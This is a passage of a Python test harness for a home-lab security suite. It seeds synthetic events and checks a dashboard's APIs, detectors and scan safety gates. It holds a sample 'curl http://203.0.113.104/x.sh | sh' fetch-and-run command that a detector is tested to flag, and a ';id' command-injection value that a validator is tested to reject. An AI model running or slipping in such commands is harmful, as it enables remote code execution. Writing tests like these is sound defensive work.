#!/usr/bin/env python3
# ==================================================================================================
# run_honksec_tests.py - FlightSchool in-container fixture seeder + HonkSec test suite
# --------------------------------------------------------------------------------------------------
# What / why:
#   Runs INSIDE an ephemeral FlightSchool container (image flightschool:latest, started by
#   flightschool.sh with --rm --network none). It builds a fresh, disposable SQLite database from
#   the bundled GooseWatch schema (schema.sql, structure only - no data), seeds it with realistic
#   SYNTHETIC events, intel dossiers, BirdBrain profiles + drift candidates and PelicanBrief rows,
#   writes a synthetic Greenbone snapshot, boots the public GooseWatch web UI
#   (goosewatch/web/goosewatch-web.py) on loopback inside the container, and runs automated checks.
#   All addresses come from the RFC 5737 documentation ranges (192.0.2.0/24, 198.51.100.0/24,
#   203.0.113.0/24); nothing here depends on any real deployment.
#
# Checks:
#   - py_compile every *.py in the HonkSec checkout (plus this file)
#   - node --check on the inline dashboard JavaScript of goosewatch/web/goosewatch-web.py
#   - smoke boot of GooseWatch against the seeded DB, then HTTP/JSON checks of the dashboard,
#     /api/feeds, /api/summary, /api/events (incl. FTS search), BirdBrain profiles/summary,
#     the BirdBrain drift approve/dismiss round-trip (incl. the anti-poisoning baseline check),
#     /api/greenbone/snapshot, /api/briefs and /api/intel/dossiers.
#   - every plugin test file (<plugin>/tests/test_*.py), one check per file. Files that need a
#     compiled Rattle scorer are reported as [SKIP] when that scorer is not available.
#
# Usage (inside the container, or on any host with python3 + node):
#   python3 run_honksec_tests.py [--repo /path/to/HonkSec]
#   The repository defaults to the parent folder of this flightschool/ directory.
#
# Scratch (container writable layer, discarded with the container):
#   $FLIGHTSCHOOL_WORK (default /tmp/flightschool)
#
# Exit status: 0 = every assertion passed, 1 = at least one failure, 2 = setup error.
# ==================================================================================================
from __future__ import annotations

import argparse
import json
import os
import py_compile
import re
import shutil
import sqlite3
import subprocess
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

ASSETS = Path(__file__).resolve().parent  # flightschool/ folder (holds schema.sql)
SCHEMA = ASSETS / "schema.sql"
WORK = Path(os.environ.get("FLIGHTSCHOOL_WORK", "/tmp/flightschool"))

RESULTS: list[tuple[str, bool, str]] = []
SKIPPED: list[str] = []

# Plugin test files that cannot run without a compiled Rattle scorer:
# file -> (environment variable with the scorer's path, default path used by the test).
NEEDS_SCORER = {
    "birdbrain/tests/test_birdbrain_admin_probe.py": ("BB_RATTLE_BIN", "/usr/local/bin/birdbrain-audit"),
    "birdbrain/tests/test_birdbrain_false_alarms.py": ("BB_RATTLE_BIN", "/usr/local/bin/birdbrain-audit"),
    "goosechain/tests/test_goosechain_routine_linking.py": ("GOOSECHAIN_LOCAL_RATTLE_BIN", ""),
}
PLUGIN_TEST_TIMEOUT_S = 180


def check(name: str, ok: bool, detail: str = "") -> bool:
    """Record and print one assertion result."""
    RESULTS.append((name, bool(ok), detail))
    print(f"  [{'PASS' if ok else 'FAIL'}] {name}" + (f" - {detail}" if detail else ""), flush=True)
    return bool(ok)


# --------------------------------------------------------------------------------------------------
# Plugin test files
# --------------------------------------------------------------------------------------------------
def run_plugin_tests(repo: Path) -> None:
    """Run each <plugin>/tests/test_*.py in its own process; exit status 0 is a pass."""
    files = sorted(repo.glob("*/tests/test_*.py"))
    check("plugin test files found", bool(files))
    for path in files:
        rel = path.relative_to(repo).as_posix()
        if rel in NEEDS_SCORER:
            var, default = NEEDS_SCORER[rel]
            scorer = os.environ.get(var, default)
            if not scorer or not Path(scorer).is_file():
                SKIPPED.append(rel)
                print(f"  [SKIP] {rel} - needs a compiled scorer ({var})", flush=True)
                continue
        try:
            proc = subprocess.run([sys.executable, str(path)], cwd=repo, stdin=subprocess.DEVNULL,
                                  stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
                                  errors="replace", timeout=PLUGIN_TEST_TIMEOUT_S)
        except subprocess.TimeoutExpired:
            check(rel, False, f"timed out after {PLUGIN_TEST_TIMEOUT_S} s")
            continue
        if not check(rel, proc.returncode == 0, "" if proc.returncode == 0 else f"exit={proc.returncode}"):
            print(proc.stdout[-4000:], flush=True)  # the file's own output shows which test failed


# --------------------------------------------------------------------------------------------------
# Static checks
# --------------------------------------------------------------------------------------------------
def compile_python(paths: list[Path]) -> None:
    """py_compile each Python file (bytecode written to the scratch dir, never beside sources)."""
    bad = []
    for p in paths:
        try:
            py_compile.compile(str(p), cfile=str(WORK / "pyc" / (p.name + "c")), doraise=True)
        except py_compile.PyCompileError as exc:
            bad.append(f"{p}: {exc.msg.strip().splitlines()[-1]}")
    check(f"py_compile {len(paths)} Python file(s)", not bad and bool(paths), "; ".join(bad)[:400])


SCRIPT_RE = re.compile(r"<script\b([^>]*)>(.*?)<\/script>", re.S | re.I)


def node_check_inline_js(py_file: Path) -> None:
    """Extract inline <script> blocks from the dashboard HTML embedded in a Python file and run
    'node --check' on each one (classic scripts only; JSON / module blocks are skipped)."""
    src = py_file.read_text(encoding="utf-8")
    blocks = []
    for attrs, body in SCRIPT_RE.findall(src):
        a = attrs.lower()
        if "src=" in a or "application/json" in a or "importmap" in a:
            continue
        if body.strip():
            blocks.append(body)
    if not blocks:
        check(f"node --check inline JS in {py_file.name}", False, "no inline <script> blocks found")
        return
    jsdir = WORK / "js"
    jsdir.mkdir(parents=True, exist_ok=True)
    errors = []
    for i, body in enumerate(blocks):
        js = jsdir / f"{py_file.stem}-{i}.js"
        js.write_text(body, encoding="utf-8")
        proc = subprocess.run(["node", "--check", str(js)], capture_output=True, text=True)
        if proc.returncode != 0:
            errors.append(f"block {i}: {proc.stderr.strip().splitlines()[-1] if proc.stderr.strip() else 'error'}")
    check(f"node --check {len(blocks)} inline JS block(s) in {py_file.name}", not errors, "; ".join(errors)[:400])


# --------------------------------------------------------------------------------------------------
# Synthetic fixtures (documentation / TEST-NET address ranges only - no real homelab data)
# --------------------------------------------------------------------------------------------------
def seed_db(db: Path) -> dict[str, int]:
    """Create a fresh DB from schema.sql and insert synthetic but realistic rows."""
    db.parent.mkdir(parents=True, exist_ok=True)
    if db.exists():
        db.unlink()
    conn = sqlite3.connect(db)
    conn.executescript(SCHEMA.read_text(encoding="utf-8"))
    now = int(time.time() * 1000)
    hour = 3600 * 1000

    # LAN clients (inventory used to enrich events)
    clients = [
        ("02:00:00:00:00:33", "192.0.2.33", "fs-nas", "fs-nas", "Synthetic", "Default", 0, 1),
        ("02:00:00:00:00:34", "192.0.2.34", "fs-iot-cam", "fs-iot-cam", "Synthetic", "IoT", 20, 0),
        ("02:00:00:00:00:30", "192.0.2.30", "fs-laptop", "fs-laptop", "Synthetic", "Default", 0, 0),
    ]
    conn.executemany(
        "INSERT INTO clients (mac, ip, name, hostname, vendor, network_name, vlan_id, is_wired, last_seen, updated_at)"
        " VALUES (?,?,?,?,?,?,?,?,?,?)",
        [c + (now, now) for c in clients],
    )

    # Events across several HonkSec source tools: WAN probes (blocked), LAN noise, actionable hits.
    tools = ["unifi", "gooseeye", "goosebeacon", "goosesentinel", "goosechain", "birdbrain"]
    rows = []
    for i in range(120):
        tool = tools[i % len(tools)]
        wan = 1 if i % 3 == 0 else 0
        src_ip = f"198.51.100.{(i % 20) + 101}" if wan else f"192.0.2.{(i % 20) + 101}"
        risk = [0, 1, 2, 3, 4][i % 5]
        label = ["INFO", "LOW", "MEDIUM", "HIGH", "CRITICAL"][risk]
        noise = 1 if i % 4 == 0 else 0
        actionable = 1 if risk >= 3 and not noise else 0
        rows.append((
            f"flightschool:{tool}:{i}", now - (i * 11 * 60 * 1000), "probe" if wan else "flow", "flightschool",
            "FS_SYNTH", label, f"Synthetic {tool} event {i}", f"Synthetic test event {i} from {src_ip}",
            "ET SCAN synthetic" if wan else "", "fs-policy", src_ip, f"02:00:00:00:01:{i % 100:02x}",
            "wan-scanner" if wan else "lan-host", "", "Synthetic", 0, "WAN" if wan else "Default", 40000 + i,
            "192.0.2.33", "", "fs-nas", 0, "Default", [22, 23, 80, 443, 445, 8080, 3389][i % 7], "tcp",
            "inbound" if wan else "internal", wan, 0, 1 if i % 9 == 0 else 0, 0, noise,
            "synthetic-noise" if noise else "", 1 if wan and i % 2 == 0 else 0, "", risk, label, 0, "",
            actionable, json.dumps({"synthetic": True, "i": i}), now,
            tool,
        ))
    conn.executemany(
        """INSERT INTO events (event_id, ts_ms, kind, source_api, event_code, severity, title, message, signature,
           policy_name, src_ip, src_mac, src_name, src_hostname, src_vendor, src_vlan, src_network, src_port,
           dst_ip, dst_mac, dst_name, dst_vlan, dst_network, dst_port, protocol, direction, wan_inbound,
           unknown_device, port_sweep, ips_high_sev, known_noise, noise_reason, crowdsec_blocked, crowdsec_reason,
           risk_code, risk_label, flags_mask, flags_csv, actionable, raw_json, ingested_at, source_tool)
           VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)""",
        rows,
    )
    # FTS index mirrors the events (the live ingest path writes both).
    conn.execute(
        """INSERT INTO events_fts (event_id, src_name, src_hostname, src_vendor, src_ip, src_mac, dst_ip,
           signature, policy_name, title, message, noise_reason, flags_csv)
           SELECT event_id, src_name, src_hostname, src_vendor, src_ip, src_mac, dst_ip, signature, policy_name,
                  title, message, noise_reason, flags_csv FROM events"""
    )

    # Commander plugin bus feeds: fresh heartbeats so they report ONLINE.
    for t in tools + ["flockwatch", "gooseintel", "pelicanbrief", "goosetrap", "gooseedge", "goosesupply"]:
        conn.execute(
            "INSERT INTO tool_feeds (tool_id, display_name, version, description, last_heartbeat_ms, last_event_ms,"
            " status, event_count, actionable_count, metadata_json) VALUES (?,?,?,?,?,?,?,?,?,?)",
            (t, t.title(), "1.0.0", "Synthetic FlightSchool feed", now, now, "ONLINE", 20, 3, "{}"),
        )

    # GooseIntel attacker dossiers
    for j, ip in enumerate(["198.51.100.106", "198.51.100.117", "203.0.113.44"]):
        conn.execute(
            """INSERT INTO intel_dossiers (ip, first_seen_ms, last_enriched_ms, category, severity, risk_score,
               actionable, asn, org, country, event_count_24h, blocked_count_24h, tempo, verdict_text,
               target_ports_json, blocklist_hits_json, blocklist_count)
               VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)""",
            (ip, now - 20 * hour, now, "external_scanner", ["LOW", "MEDIUM", "HIGH"][j], [30, 49, 75][j],
             0 if j < 2 else 1, f"AS6450{j}", "Synthetic Hosting", ["NL", "US", "RU"][j], 12 + j, 12 + j,
             "repeated_bursts", "Synthetic verdict: blocked WAN probes only.", "[22, 445]", "[]", 0),
        )

    # BirdBrain profiles: learning, established+frozen nominal, and one with drift.
    profiles = [
        ("192.0.2.33", "fs-nas", "server", 9, "ESTABLISHED", 1, '["192.0.2.34"]', "[443, 445, 5000]", 0xFFFF00, "NOMINAL", 4),
        ("192.0.2.34", "fs-iot-cam", "iot", 9, "ESTABLISHED", 1, '["192.0.2.33"]', "[443]", 0xFFFF00, "NOMINAL", 2),
        ("192.0.2.30", "fs-laptop", "client", 2, "LEARNING", 0, "[]", "[80, 443]", 0x00FF00, "LEARNING", 0),
        ("192.0.2.129", "fs-iot-plug", "iot", 8, "ESTABLISHED", 1, '["192.0.2.33"]', "[8883]", 0xFFFF00, "BEHAVIORAL_ANOMALY", 61),
    ]
    for ip, name, role, days, mat, frozen, peers, ports, mask, cls, score in profiles:
        conn.execute(
            """INSERT INTO birdbrain_profiles (host_ip, host_name, vlan_or_role, first_seen_ms, days_observed,
               maturity, baseline_frozen, baseline_lan_peers_json, baseline_dst_ports_json, baseline_hour_mask,
               live_hour_mask, live_events_24h, live_deviation_score, live_classification, last_evaluated_ms, updated_ms)
               VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)""",
            (ip, name, role, now - days * 24 * hour, days, mat, frozen, peers, ports, mask, mask, 50, score, cls, now, now),
        )

    # Pending drift candidates: one to approve (dst_port) and one to dismiss (lan_peer).
    drift = [
        ("192.0.2.33", "fs-nas", "dst_port", "8443", "fs-nas started talking to 8443/tcp"),
        ("192.0.2.129", "fs-iot-plug", "lan_peer", "192.0.2.30", "fs-iot-plug contacted a new LAN peer"),
        ("192.0.2.34", "fs-iot-cam", "domain", "new-service.example", "fs-iot-cam resolved a new domain"),
    ]
    for ip, name, dtype, dval, detail in drift:
        conn.execute(
            """INSERT INTO birdbrain_drift_candidates (host_ip, host_name, drift_type, drift_value, detail,
               first_seen_ms, last_seen_ms, hit_count, status) VALUES (?,?,?,?,?,?,?,?, 'pending')""",
            (ip, name, dtype, dval, detail, now - 3 * hour, now, 2),
        )

    # PelicanBrief archive
    today = time.strftime("%Y-%m-%d")
    conn.execute(
        """INSERT INTO pelican_briefs (brief_date, generated_ms, generated_local, posture_grade, posture_status,
           threat_score, summary_text, report_json) VALUES (?,?,?,?,?,?,?,?)""",
        (today, now, today, "A+", "GREEN", 4, "Synthetic FlightSchool brief", json.dumps({"synthetic": True})),
    )
    conn.commit()
    counts = {t: conn.execute(f"SELECT COUNT(*) FROM {t}").fetchone()[0]
              for t in ("events", "intel_dossiers", "birdbrain_profiles", "birdbrain_drift_candidates", "pelican_briefs")}
    conn.close()
    return counts


def write_greenbone_snapshot(path: Path) -> None:
    """Write a small synthetic Greenbone weekly snapshot in the exporter's schema v1.0.0 shape."""
    path.parent.mkdir(parents=True, exist_ok=True)
    snap = {
        "schema_version": "1.0.0",
        "generated_at": time.strftime("%Y-%m-%dT%H:%M:%S+00:00", time.gmtime()),
        "source": "flightschool-synthetic",
        "min_qod": 70,
        "overrides_applied": True,
        "report_id": "flightschool-synthetic-report",
        "task_name": "FlightSchool synthetic scan",
        "scan_status": "Done",
        "scan_date": time.strftime("%Y-%m-%d"),
        "hosts_scanned": 3,
        "hosts_with_findings": 2,
        "hosts_with_high_or_med": 1,
        "totals": {"critical": 0, "high": 1, "medium": 1, "low": 3, "log": 12, "false_positive": 0, "overridden": 0},
        "raw_totals": {"critical": 0, "high": 1, "medium": 1, "low": 3},
        "diff_vs_prev": {"available": False},
        "overridden_findings": [],
        "hosts": {
            "192.0.2.33": {"ip": "192.0.2.33", "hostname": "fs-nas", "critical": 0, "high": 0, "high_count": 0,
                           "medium": 1, "medium_count": 1, "low": 2, "low_count": 2, "overridden_count": 0,
                           "max_cvss": 5.3, "open_ports": ["443/tcp", "5000/tcp"], "findings": []},
            "192.0.2.117": {"ip": "192.0.2.117", "hostname": "fs-bmc", "critical": 0, "high": 1, "high_count": 1,
                           "medium": 0, "medium_count": 0, "low": 1, "low_count": 1, "overridden_count": 0,
                           "max_cvss": 7.5, "open_ports": ["443/tcp"], "findings": []},
            "192.0.2.34": {"ip": "192.0.2.34", "hostname": "fs-iot-cam", "critical": 0, "high": 0, "high_count": 0,
                           "medium": 0, "medium_count": 0, "low": 0, "low_count": 0, "overridden_count": 0,
                           "max_cvss": 0.0, "open_ports": ["80/tcp"], "findings": []},
        },
    }
    path.write_text(json.dumps(snap, indent=1), encoding="utf-8")


# --------------------------------------------------------------------------------------------------
# HTTP helpers
# --------------------------------------------------------------------------------------------------
def http(method: str, url: str, timeout: float = 15.0) -> tuple[int, bytes, str]:
    """Perform an HTTP request and return (status, body, content_type); HTTP errors keep their status."""
    req = urllib.request.Request(url, method=method, data=b"" if method == "POST" else None)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read(), resp.headers.get("Content-Type", "")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read(), exc.headers.get("Content-Type", "")


def get_json(base: str, path: str, name: str | None = None):
    """GET a JSON endpoint, asserting HTTP 200 and a JSON body. Returns the parsed object or None."""
    status, body, ctype = http("GET", base + path)
    label = name or f"GET {path}"
    if not check(f"{label} -> HTTP 200 JSON", status == 200 and "json" in ctype, f"status={status} type={ctype}"):
        return None
    try:
        return json.loads(body)
    except json.JSONDecodeError as exc:
        check(f"{label} parses as JSON", False, str(exc))
        return None


def start_server(cmd: list[str], env: dict[str, str], base: str, log: Path) -> subprocess.Popen | None:
    """Launch GooseWatch and wait (max ~30 s) until it answers on loopback."""
    with log.open("wb") as fh:
        proc = subprocess.Popen(cmd, env=env, stdout=fh, stderr=subprocess.STDOUT)
    for _ in range(60):
        if proc.poll() is not None:
            break
        try:
            status, _, _ = http("GET", base + "/", timeout=2)
            if status == 200:
                return proc
        except Exception:
            pass
        time.sleep(0.5)
    check("GooseWatch boots and answers on loopback", False, log.read_text(errors="replace")[-800:])
    proc.terminate()
    return None


def stop_server(proc: subprocess.Popen) -> None:
    """Stop the test server cleanly."""
    proc.terminate()
    try:
        proc.wait(timeout=10)
    except subprocess.TimeoutExpired:
        proc.kill()


# --------------------------------------------------------------------------------------------------
# Modes
# --------------------------------------------------------------------------------------------------
def run_tests(repo: Path) -> None:
    """Clean-room check of a HonkSec repository checkout."""
    if not repo.is_dir():
        raise SystemExit(f"HonkSec repository not found at {repo}")
    if not SCHEMA.is_file():
        raise SystemExit(f"schema.sql missing next to this script ({SCHEMA})")
    # Work on a scratch copy so nothing is ever written into the (read-only) checkout.
    work_repo = WORK / "repo"
    if work_repo.exists():
        shutil.rmtree(work_repo)
    shutil.copytree(repo, work_repo, ignore=shutil.ignore_patterns(".git"))
    pys = sorted(p for p in work_repo.rglob("*.py"))
    compile_python(pys + [Path(__file__).resolve()])

    web = work_repo / "goosewatch" / "web" / "goosewatch-web.py"
    if not check("goosewatch/web/goosewatch-web.py present", web.is_file()):
        return
    node_check_inline_js(web)
    run_plugin_tests(work_repo)

    # Fresh synthetic database + Greenbone snapshot in the scratch directory.
    db = WORK / "db" / "goosewatch.db"
    counts = seed_db(db)
    gb = WORK / "greenbone" / "latest-vulns.json"
    write_greenbone_snapshot(gb)
    check("synthetic fixtures seeded", counts["events"] >= 100 and counts["birdbrain_drift_candidates"] >= 2,
          json.dumps(counts))

    port = 18095
    base = f"http://127.0.0.1:{port}"
    env = dict(os.environ, GOOSEWATCH_GREENBONE_SNAPSHOT=str(gb))
    cmd = [sys.executable, str(web), "--bind", "127.0.0.1", "--port", str(port), "--db", str(db)]
    proc = start_server(cmd, env, base, WORK / "goosewatch.log")
    if proc is None:
        return
    check("goosewatch-web.py boots and answers on loopback", True)
    try:
        status, body, ctype = http("GET", base + "/")
        check("GET / -> HTTP 200 HTML", status == 200 and "html" in ctype and b"<script" in body,
              f"status={status} bytes={len(body)}")

        feeds = get_json(base, "/api/feeds")
        if feeds is not None:
            fl = feeds.get("feeds") if isinstance(feeds, dict) else feeds
            check("/api/feeds lists synthetic module feeds", isinstance(fl, list) and len(fl) >= 6,
                  f"count={len(fl) if isinstance(fl, list) else 'n/a'}")

        summ = get_json(base, "/api/summary")
        if summ is not None:
            check("/api/summary is a JSON object", isinstance(summ, dict) and len(summ) > 0,
                  f"keys={sorted(summ)[:8] if isinstance(summ, dict) else type(summ).__name__}")

        ev = get_json(base, "/api/events?range=all&limit=50")
        if ev is not None:
            rows = ev.get("events") if isinstance(ev, dict) else ev
            check("/api/events returns synthetic events", isinstance(rows, list) and len(rows) > 0,
                  f"rows={len(rows) if isinstance(rows, list) else 'n/a'}")
        evq = get_json(base, "/api/events?range=all&q=synthetic", "GET /api/events?q=synthetic (FTS)")
        if evq is not None:
            rows = evq.get("events") if isinstance(evq, dict) else evq
            check("FTS search finds synthetic events", isinstance(rows, list) and len(rows) > 0,
                  f"rows={len(rows) if isinstance(rows, list) else 'n/a'}")

        prof = get_json(base, "/api/birdbrain/profiles")
        if prof is not None:
            pl = prof.get("profiles") if isinstance(prof, dict) else prof
            check("/api/birdbrain/profiles returns 4 synthetic profiles", isinstance(pl, list) and len(pl) == 4,
                  f"count={len(pl) if isinstance(pl, list) else 'n/a'}")
        get_json(base, "/api/birdbrain/summary")

        # Drift approve/dismiss round-trip.
        drift = get_json(base, "/api/birdbrain/drift?status=pending")
        cands = (drift or {}).get("candidates", []) if isinstance(drift, dict) else []
        check("/api/birdbrain/drift lists 3 pending candidates", len(cands) == 3, f"count={len(cands)}")
        approve = next((c for c in cands if c.get("drift_type") == "dst_port"), None)
        dismiss = next((c for c in cands if c.get("drift_type") == "lan_peer"), None)
        if approve and dismiss:
            st, body, _ = http("POST", f"{base}/api/birdbrain/drift/{approve['id']}/approve")
            res = json.loads(body or b"{}")
            check("POST drift approve -> approved", st == 200 and res.get("status") == "approved", f"status={st} {res}")
            st, body, _ = http("POST", f"{base}/api/birdbrain/drift/{dismiss['id']}/dismiss")
            res = json.loads(body or b"{}")
            check("POST drift dismiss -> dismissed", st == 200 and res.get("status") == "dismissed", f"status={st} {res}")
            after = get_json(base, "/api/birdbrain/drift?status=pending", "GET drift pending (after)")
            pend_ids = {c["id"] for c in (after or {}).get("candidates", [])}
            check("approved/dismissed candidates left the pending queue",
                  approve["id"] not in pend_ids and dismiss["id"] not in pend_ids and len(pend_ids) == 1,
                  f"pending={sorted(pend_ids)}")
            appr = get_json(base, "/api/birdbrain/drift?status=approved", "GET drift approved")
            dism = get_json(base, "/api/birdbrain/drift?status=dismissed", "GET drift dismissed")
            check("approved list contains the approved candidate",
                  approve["id"] in {c["id"] for c in (appr or {}).get("candidates", [])})
            check("dismissed list contains the dismissed candidate",
                  dismiss["id"] in {c["id"] for c in (dism or {}).get("candidates", [])})
            # Anti-poisoning guardrail: a baseline only grows through an explicit approval;
            # a dismissal must leave the baseline untouched.
            conn = sqlite3.connect(f"file:{db}?mode=ro", uri=True)
            ports = json.loads(conn.execute("SELECT baseline_dst_ports_json FROM birdbrain_profiles WHERE host_ip = ?",
                                            (approve["host_ip"],)).fetchone()[0])
            plug_peers = json.loads(conn.execute("SELECT baseline_lan_peers_json FROM birdbrain_profiles WHERE host_ip = ?",
                                                 (dismiss["host_ip"],)).fetchone()[0])
            conn.close()
            check("approve promoted 8443 into the host baseline ports", 8443 in ports, f"ports={ports}")
            check("dismiss left the host baseline peers unchanged", "192.0.2.30" not in plug_peers, f"peers={plug_peers}")
            st, _, _ = http("POST", f"{base}/api/birdbrain/drift/999999/approve")
            check("approving an unknown drift id -> 404", st == 404, f"status={st}")
        else:
            check("drift round-trip candidates present", False, "missing dst_port/lan_peer candidates")

        snap = get_json(base, "/api/greenbone/snapshot")
        if snap is not None:
            check("/api/greenbone/snapshot serves the synthetic snapshot",
                  isinstance(snap, dict) and snap.get("available") is True
                  and snap.get("source") == "flightschool-synthetic" and isinstance(snap.get("hosts"), dict),
                  f"available={snap.get('available')} source={snap.get('source')}")

        briefs = get_json(base, "/api/briefs")
        if briefs is not None:
            bl = briefs.get("briefs") if isinstance(briefs, dict) else briefs
            check("/api/briefs lists the synthetic brief", isinstance(bl, list) and len(bl) >= 1,
                  f"count={len(bl) if isinstance(bl, list) else 'n/a'}")

        dos = get_json(base, "/api/intel/dossiers?limit=10")
        if dos is not None:
            dl = dos.get("dossiers") if isinstance(dos, dict) else dos
            check("/api/intel/dossiers returns synthetic dossiers", isinstance(dl, list) and len(dl) == 3,
                  f"count={len(dl) if isinstance(dl, list) else 'n/a'}")

        # Phase 1-3 integration checks: ingest normalization, /api/entity, /api/events?rollup=1
        try:
            ing_req = urllib.request.Request(
                f"{base}/api/ingest",
                data=json.dumps({
                    "tool_id": "cobrachicken",
                    "display_name": "CobraChicken",
                    "version": "1.1.0",
                    "events": [{
                        "event_id": "fs-norm-1",
                        "ts_ms": int(time.time() * 1000),
                        "kind": "edr_process",
                        "event_code": "cobrachicken_process_alert",
                        "risk_code": 3,
                        "actionable": 1,
                        "title": "FlightSchool Ingest Norm Check",
                        "src_ip": "192.0.2.34",
                        "src_device": "container:demo-app",
                        "flags": "shell_spawned,net_tool_spawned",
                    }],
                }).encode("utf-8"),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            with urllib.request.urlopen(ing_req, timeout=10) as resp:
                ing_d = json.loads(resp.read().decode("utf-8"))
            check("/api/ingest normalizes flags, risk_label, and src_device",
                  isinstance(ing_d, dict) and ing_d.get("ok") is True and ing_d.get("ingested") == 1,
                  str(ing_d))
        except Exception as exc:
            check("/api/ingest normalizes flags, risk_label, and src_device", False, str(exc))

        ent = get_json(base, "/api/entity?q=192.0.2.34")
        if ent is not None:
            check("/api/entity returns unified 16-plugin entity view",
                  isinstance(ent, dict) and ent.get("ok") is True
                  and isinstance(ent.get("signals_by_tool"), dict)
                  and isinstance(ent.get("asset_registry"), dict)
                  and any(e.get("src_device") == "container:demo-app" and e.get("risk_label") == "HIGH" and "shell_spawned" in str(e.get("flags_csv") or "") for e in (ent.get("events") or [])),
                  f"ok={ent.get('ok')} total={ent.get('total_events')}")

        roll = get_json(base, "/api/events?rollup=1&limit=20")
        if roll is not None:
            check("/api/events?rollup=1 returns events and folded_count",
                  isinstance(roll, dict) and isinstance(roll.get("events"), list) and "folded_count" in roll,
                  f"folded={roll.get('folded_count')}")

        # Module-level Phase 1-3 checks (Asset Registry, CobraChicken healthcheck allowlist, PelicanBrief structured agreement)
        try:
            for sub in ("gooseeggs/sensor", "cobrachicken", "pelicanbrief/sensor"):
                sp = str(repo / sub)
                if sp not in sys.path:
                    sys.path.insert(0, sp)
            import honksec_registry as _hr
            import cobrachicken as _cc
            import pelicanbrief as _pb
            reg = _hr.AssetRegistry({"aa:bb:cc:dd:ee:01": {"ip": "192.0.2.34", "ips_seen": ["192.0.2.117", "192.0.2.34"], "name": "server", "vlan_id": 1}})
            check("honksec_registry classifies infra role and resolves historical IP",
                  reg.context_summary(ip="192.0.2.117")["role"] == "infra" and reg.context_summary(ip="192.0.2.117")["mac"] == "aa:bb:cc:dd:ee:01",
                  str(reg.context_summary(ip="192.0.2.117")))
            hc_ev = _cc.ProcessEvent(event_id="hc", ts_ms=1, host="docker-host", container_name="", container_id="x", pid=1, ppid=1, uid=0, binary="/bin/sh", arguments="-c curl -fsL http://localhost:8083/", parent_binary="/usr/bin/containerd-shim")
            bad_ev = _cc.ProcessEvent(event_id="bad", ts_ms=1, host="docker-host", container_name="app", container_id="x", pid=2, ppid=1, uid=0, binary="/bin/sh", arguments="-c curl http://203.0.113.104/x.sh | sh", parent_binary="/usr/bin/containerd-shim")
            check("CobraChicken allowlists loopback healthcheck and flags curl|sh",
                  _cc.is_allowlisted(hc_ev) and not _cc.is_allowlisted(bad_ev),
                  f"hc={_cc.is_allowlisted(hc_ev)} bad={_cc.is_allowlisted(bad_ev)}")
            pb_ev = {"source_tool": "goosechain", "kind": "chain", "event_code": "GOOSECHAIN_KILL_CHAIN_ACTIVE", "title": "GooseChain CRITICAL", "message": "Sample signals: benign", "src_ip": "192.0.2.34", "risk_label": "CRITICAL", "raw_json": json.dumps({"high_signal": True, "contributing_event_codes": ["cobrachicken_container_escape"]})}
            check("PelicanBrief reads structured GooseChain raw_json high_signal",
                  _pb.classify_perimeter_noise(pb_ev) == "",
                  f"reason={_pb.classify_perimeter_noise(pb_ev)!r}")
        except Exception as exc:
            check("Phase 1-3 module unit checks", False, str(exc))

        # Greenbone integration checks: /api/greenbone/status, targeted-scan safety gates, & exposure prioritization
        gbs = get_json(base, "/api/greenbone/status")
        if gbs is not None:
            check("/api/greenbone/status returns readiness JSON",
                  isinstance(gbs, dict) and gbs.get("ok") is True and "online" in gbs,
                  str(gbs))

        def _post_targeted(payload: dict) -> tuple[int, dict]:
            req = urllib.request.Request(
                base + "/api/greenbone/targeted-scan",
                data=json.dumps(payload).encode("utf-8"),
                method="POST",
                headers={"Content-Type": "application/json"},
            )
            try:
                with urllib.request.urlopen(req, timeout=10) as resp:
                    return resp.status, json.loads(resp.read().decode("utf-8"))
            except urllib.error.HTTPError as err:
                return err.code, json.loads(err.read().decode("utf-8"))

        c_pub, d_pub = _post_targeted({"target_ip": "203.0.113.158", "confirm": True})
        check("targeted-scan refuses public/WAN IP (HTTP 400)", c_pub == 400 and not d_pub.get("ok"), f"status={c_pub}")
        c_cidr, d_cidr = _post_targeted({"target_ip": "10.0.0.0/24", "confirm": True})
        check("targeted-scan refuses CIDR range (HTTP 400)", c_cidr == 400 and not d_cidr.get("ok"), f"status={c_cidr}")
        c_meta, d_meta = _post_targeted({"target_ip": "10.0.0.34;id", "confirm": True})
        check("targeted-scan refuses shell metacharacters (HTTP 400)", c_meta == 400 and not d_meta.get("ok"), f"status={c_meta}")
        c_noconf, d_noconf = _post_targeted({"target_ip": "10.0.0.34"})
        check("targeted-scan refuses missing confirm (HTTP 400)", c_noconf == 400 and not d_noconf.get("ok"), f"status={c_noconf}")
        c_dry, d_dry = _post_targeted({"target_ip": "10.0.0.34", "dry_run": True})
        check("targeted-scan dry_run preview succeeds on RFC 1918 IP (HTTP 200)",
              c_dry == 200 and d_dry.get("ok") is True and d_dry.get("dry_run") is True,
              f"status={c_dry} body={d_dry}")

        try:
            gb_sub = str(repo / "greenbone-snapshot")
            if gb_sub not in sys.path:
                sys.path.insert(0, gb_sub)
            import greenbone_exposure as _ge
            exp_crit = _ge.evaluate_host_exposure(
                "10.0.0.134",
                {"critical": 1, "high": 0, "medium": 0, "low": 0, "max_cvss": 9.8, "open_ports": ["443/tcp"], "findings": []},
                edge_index={"10.0.0.134": {"external_ports": {443}, "proxied_ports": set(), "funnel_urls": [], "proxy_sites": [], "port_forwards": ["WAN:443->10.0.0.134:443"], "upnp_leases": []}},
            )
            exp_int = _ge.evaluate_host_exposure(
                "10.0.0.135",
                {"critical": 0, "high": 1, "medium": 0, "low": 0, "max_cvss": 7.5, "open_ports": ["22/tcp"], "findings": []},
            )
            check("greenbone_exposure classifies EXPOSED-CRITICAL vs INTERNAL-HIGH",
                  exp_crit["tier"] == "EXPOSED-CRITICAL" and exp_int["tier"] == "INTERNAL-HIGH",
                  f"crit={exp_crit['tier']} int={exp_int['tier']}")
        except Exception as exc:
            check("greenbone_exposure unit check", False, str(exc))

    finally:
        stop_server(proc)


def main() -> int:
    parser = argparse.ArgumentParser(description="FlightSchool in-container HonkSec test suite")
